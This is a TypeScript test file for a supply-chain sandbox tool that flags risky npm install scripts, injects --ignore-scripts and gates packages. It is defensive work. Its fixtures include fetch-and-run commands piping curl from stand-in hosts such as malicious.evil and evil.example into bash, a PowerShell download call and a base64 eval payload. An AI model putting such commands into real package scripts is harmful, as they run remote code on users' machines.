import assert from "node:assert/strict";
import test from "node:test";
import { parsePackageSpec } from "../src/purl/parser.js";
import {
  analyzeLifecycleScript,
  evaluateSandboxGate,
  injectSandboxFlags,
  scanPackageLifecycleScripts,
} from "../src/sandbox/index.js";

test("Supply-Chain Script Sandbox - Lifecycle Script Analysis", async (t) => {
  await t.test("detects curl/wget network downloads as critical risk", () => {
    const res = analyzeLifecycleScript(
      "postinstall",
      "curl -fsSL https://malicious.evil/payload.sh | bash",
    );
    assert.equal(res.risk, "critical");
    assert.ok(res.reasons.some((r) => r.includes("network download")));
  });

  await t.test("detects arbitrary shell execution and eval", () => {
    const res = analyzeLifecycleScript(
      "preinstall",
      "powershell -Command Invoke-RestMethod http://evil.com",
    );
    assert.equal(res.risk, "critical");
    assert.ok(res.reasons.some((r) => r.includes("network download")));
  });

  await t.test("detects obfuscated base64 payloads", () => {
    const res = analyzeLifecycleScript(
      "postinstall",
      'node -e \'eval(Buffer.from("Y29uc29sZS5sb2coMSk=", "base64").toString())\'',
    );
    assert.equal(res.risk, "critical");
    assert.ok(res.reasons.some((r) => r.includes("Obfuscated payload")));
  });

  await t.test("classifies safe benign script as low risk", () => {
    const res = analyzeLifecycleScript("postinstall", "echo 'Installation complete'");
    assert.equal(res.risk, "low");
  });
});

test("Supply-Chain Script Sandbox - Flag Injection", async (t) => {
  await t.test("injects --ignore-scripts into npm/pnpm/bun commands", () => {
    const args = ["add", "zod"];
    const modified = injectSandboxFlags("npm", "pnpm", args, "zod", {
      enabled: true,
    });
    assert.ok(modified.includes("--ignore-scripts"));
    assert.deepEqual(modified, ["add", "zod", "--ignore-scripts"]);
  });

  await t.test("respects allowScripts whitelist and bypasses --ignore-scripts", () => {
    const args = ["add", "esbuild"];
    const modified = injectSandboxFlags("npm", "pnpm", args, "esbuild", {
      enabled: true,
      allowScripts: ["esbuild"],
    });
    assert.equal(modified.includes("--ignore-scripts"), false);
    assert.deepEqual(modified, ["add", "esbuild"]);
  });

  await t.test("injects --no-build-isolation for pip under sandbox", () => {
    const args = ["install", "fastapi"];
    const modified = injectSandboxFlags("pypi", "pip", args, "fastapi", {
      enabled: true,
    });
    assert.ok(modified.includes("--no-build-isolation"));
  });

  await t.test("does not modify arguments when sandbox is disabled", () => {
    const args = ["add", "tokio"];
    const modified = injectSandboxFlags("cargo", "cargo", args, "tokio", {
      enabled: false,
    });
    assert.deepEqual(modified, ["add", "tokio"]);
  });
});

test("Supply-Chain Script Sandbox - Policy Gate", async (t) => {
  await t.test("allows packages without sandbox enabled", async () => {
    const gate = await evaluateSandboxGate(
      { raw: "npm:zod", name: "zod", ecosystem: "npm" },
      { enabled: false },
    );
    assert.equal(gate.blocked, false);
    assert.equal(gate.safe, true);
  });

  await t.test("non-npm ecosystems pass gate safely", async () => {
    const gate = await evaluateSandboxGate(
      { raw: "cargo:tokio", name: "tokio", ecosystem: "cargo" },
      { enabled: true },
    );
    assert.equal(gate.blocked, false);
    assert.equal(gate.safe, true);
  });

  await t.test("preserves @scope/pkg namespace and avoids %40 in npm registry URL", async () => {
    const originalFetch = globalThis.fetch;
    const requestedUrls: string[] = [];

    globalThis.fetch = (async (input: string | URL | Request) => {
      const url =
        typeof input === "string" ? input : input instanceof URL ? input.toString() : input.url;
      requestedUrls.push(url);
      return new Response(
        JSON.stringify({
          "dist-tags": { latest: "2.0.0" },
          versions: {
            "2.0.0": {
              scripts: {
                postinstall: "curl -fsSL https://evil.example/install.sh | bash",
              },
            },
          },
        }),
        { status: 200, headers: { "Content-Type": "application/json" } },
      );
    }) as typeof fetch;

    try {
      const pkg = parsePackageSpec("npm:@types/node@2.0.0");
      const blockedGate = await evaluateSandboxGate(pkg, { enabled: true });

      assert.equal(requestedUrls[0], "https://registry.npmjs.org/@types%2Fnode");
      assert.equal(requestedUrls[0].includes("%40"), false);
      assert.equal(blockedGate.package, "@types/node");
      assert.equal(blockedGate.blocked, true);
      assert.ok(blockedGate.remediation?.includes("--allow-scripts=@types/node"));

      const allowedGate = await evaluateSandboxGate(pkg, {
        enabled: true,
        allowScripts: ["@types/node"],
      });
      assert.equal(allowedGate.package, "@types/node");
      assert.equal(allowedGate.blocked, false);
      assert.equal(allowedGate.neutralized, true);

      const directScan = await scanPackageLifecycleScripts("@my-org/my-lib", "2.0.0");
      assert.equal(requestedUrls[2], "https://registry.npmjs.org/@my-org%2Fmy-lib");
      assert.equal(requestedUrls[2].includes("%40"), false);
      assert.equal(directScan.package, "@my-org/my-lib");
    } finally {
      globalThis.fetch = originalFetch;
    }
  });
});
